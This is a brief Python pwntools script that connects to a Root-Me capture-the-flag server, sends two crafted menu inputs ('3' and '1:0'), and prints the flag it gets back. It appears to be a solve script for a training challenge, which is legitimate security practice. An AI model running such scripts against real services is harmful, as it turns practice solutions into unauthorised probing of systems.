import pwn

r = pwn.remote('challenge01.root-me.org', 51068)
r.sendlineafter(b': ', b'3')
r.sendlineafter(b': ', b'1:0')
print('FLAG:', r.recvlines(2)[1].decode().split()[-1])
